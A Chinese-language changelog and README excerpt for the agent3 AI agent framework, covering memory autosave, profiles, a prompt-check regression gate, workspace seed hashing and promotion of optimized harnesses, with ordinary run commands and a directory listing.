- **记忆自动化**：`TurnEngine._autosave_memory` 在每回合结束后后台 `retain` 任务+回答摘要到 Hindsight（不阻塞回复）；网关在 `--memory-bank` 时默认开启自动保存（`--no-save-memory` 可关）。新增 `memory_reflect`、`memory_list` 工具（可审阅/检索已存记忆）；`MEMORY_NOTE` 同步更新。
- **多 profile + 自动升级**：`agent3 profile list|current|show [name]|create <name> [--clone|--clone-all|--clone-from SRC]|use <name>|delete <name> [-y]|rename OLD NEW|export <name> [-o FILE]|import FILE [--name NAME]`；全局 `-p/--profile <name>`、`AGENT3_PROFILE` 或 `<base>/active_profile` 把 home 指向 `~/.agent3/profiles/<name>`（`default` 回默认 home）。技能/cron/config/providers/gateway.env/a2a/webhook token/浏览器态自动隔离；profile 默认输出 `<profile>/runs/<kind>`，默认网关配置 `<profile>/gateway.yaml`，记忆 bank 默认 `agent3-<profile>`（`AGENT3_MEMORY_BANK` 或显式 `--memory-bank` 可覆盖）；`gateway.yaml`/paired/approval/A2A token/历史不随 clone 复制。`agent3 upgrade check` 查看落后提交，`agent3 upgrade apply` 仅在工作区干净且可 fast-forward 时 `git merge --ff-only`（不重启进程，重启请走 `/restart`）。

### Prompt 回归门 + 影子技能库修复（v0.74.0）
- **`agent3 prompt-check [PATH…] [--json]`**（零模型费用）：harness 树 → 校验 `systemprompt.md` 必备段落
  （`## Your harness` / `## Your own source code` / `## Restarting the gateway (never from the shell)`）与硬规则条款
  （`write_file` / `request_restart` / `systemctl restart agent3-gateway`），并对拼装后的 `build_system_prompt()` 再验一次；
  技能容器 → 校验技能表卫生：frontmatter 可解析、`name` == 目录名、`description` ≤ 60 字、重名、`skills/skills/` 影子库、
  深于第一层的 `SKILL.md`。默认查 `self/` + `~/.agent3/skills`，有错退出码 1；`tests/test_prompt_check.py`（6 项）进 CI。
- **它当场抓到的真 bug**：self-review 的 `extra_roots=[user_skills_dir()]` 是技能库本身（`~/.agent3/skills`），
  而 `_skill_path` 又拼了一层 `skills/` → 新建/补丁写到 `~/.agent3/skills/skills/<name>/SKILL.md`；
  `_overlay_skills` 用 `rglob` 镜像整个库 → 每个会话工作区也拿到 `skills/skills/<name>/SKILL.md`，
  技能表里同名两条（旧的影子副本与真副本并存）。修：`_skills_base(root, tree=…)` 区分 harness 树（`root/skills`）
  与技能容器（`root` 本身），工作区恒按树处理，`skills/skills` 基址直接拒写；线上库与受影响工作区已清理。
- 4 条内置技能 description 超 60 字（84–124）→ 压到 ≤60（`skills//` 与线上会话工作区同步）。

### 会话工作区跟随 harness 升级（v0.74.1）
- 以前现有会话工作区只补「缺失文件」，`self/` 里改过的 `systemprompt.md`/技能不会进到老会话（例如 `## Restarting the gateway` 段、
  压短后的技能 description）。现在 `workspace_for` 在 `<workspace>/.agent3/seed.json` 记下每个种子文件的哈希：
  - 文件内容仍等于 seed（= agent 没改过）→ 上游 `self/` 更新时自动覆盖为新版；
  - 哈希变过（agent/用户编辑过）→ 标 `<edited>`，以后永不再被上游覆盖；
  - 没有 seed 的旧工作区（v0.74.0 之前）→ 一次性采纳上游版本，旧文件备份到 `.agent3/seed_backup/`。

### Harness² 闭环回流：`harness promote` + `optimize --repeat`（v0.79.0）
- **`agent3 harness promote SRC [--task T|--label L] [--to DIR] [--only GLOB] [--yes]`**：`optimize` 跑完只把结果留在
  `runs/.../harnesses/<label>`，从来没有一步把它送回 agent 真正跑的 harness。现在它把 **改动**（run 的 `base → chosen`）
  三方合并到目标树（默认 `self/`）：目标自己改过的文件 → `conflict`（不覆盖，给 diff 人工看）；新增技能/脚本 → `add`；
  目标没动过 → `replace`；目标分歧但改动上下文还在 → 行锚定三方合并（`core/promote.py::apply_edit`）。
  `SRC` 可以是 harness 目录，也可以是 `optimize` 运行目录（按 `optimize.json` 里选中 label，多个不同 label 必须 `--task`/`--label`）。
  默认干跑：计划先落进目标的暂存副本 → 在副本上跑 `prompt-check` → 不过就拒写（exit 2，`--force` 可强制）；
  `--yes` 先备份到 `~/.agent3/harness_backups/<name>-<ts>/` 再只写受影响的文件，重跑是 no-op；有未合并冲突 exit 1。
  真机演练（`/tmp/opt-hard` 的 `dst-business-hours` → `self/`）：3 个 add + 1 conflict（`systemprompt.md` 的 eval 基线只有 3 行，
  与生产 prompt 不可能自动合并）；门禁还当场抓到优化出来的技能 description 214 字（>60 上限）。
- **`agent3 optimize --repeat N`**：整轮 sweep 跑 N 次（各自 `<output>/repeat-r<i>` + 独立 library），写 `repeat.json`：
  每题 `base_calls` / `chosen_calls`、`mean ± sd`、`wins/ties/losses`、精确双侧符号检验 `p`、`pass_runs`、总花费；
  终端一行一题。动因是 v0.74.8 的重复测：同一 harness 同一 prompt 的 base 调用数 23/27/46 —— 比这更小的效应单样本看不见。

## 运行
```bash
export PYTHONPATH=/data/agent3/third_party/harness2:/data/agent3/src
agent3 --version
agent3 demo --k 1
agent3 eval --model deepseek-flash                   # base 基线（回归集，约 ¥0.3）
agent3 run  --task ledger-1 --k 1 --model deepseek-flash   # 真模型优化（≈¥1.3/题）
agent3 memory recall "…" --bank agent3-smoke
```

## 目录
```
src/agent3/           agent³ 包：infra/（config,http,store,obs） core/（substrate,surface,security,hooks,turn_engine,llm,budget,loopguard,compaction）
                      channels/（gateway,a2a,a2aclient,approval,media） tools/（browser,vision,tts,imagegen,web,mcp,sessions,cron,memory,todo,processes）
                      bench/（bench,evals,proposer,proposer_llm） cli/（__init__,agent,serve,bench,common）
evals/tasks/          auto-graded 评测集（36 题 = 30 回归 + 6 hard tier）
scripts/              hindsight_embed_setup.sh（内嵌 Hindsight 准备）、hindsight_up.sh、hindsight_pg_setup.sh、systemd 模板
third_party/harness2  vendored google-research/harness2 (Apache-2.0)
PLAN.md               路线、验收矩阵、分阶段
```
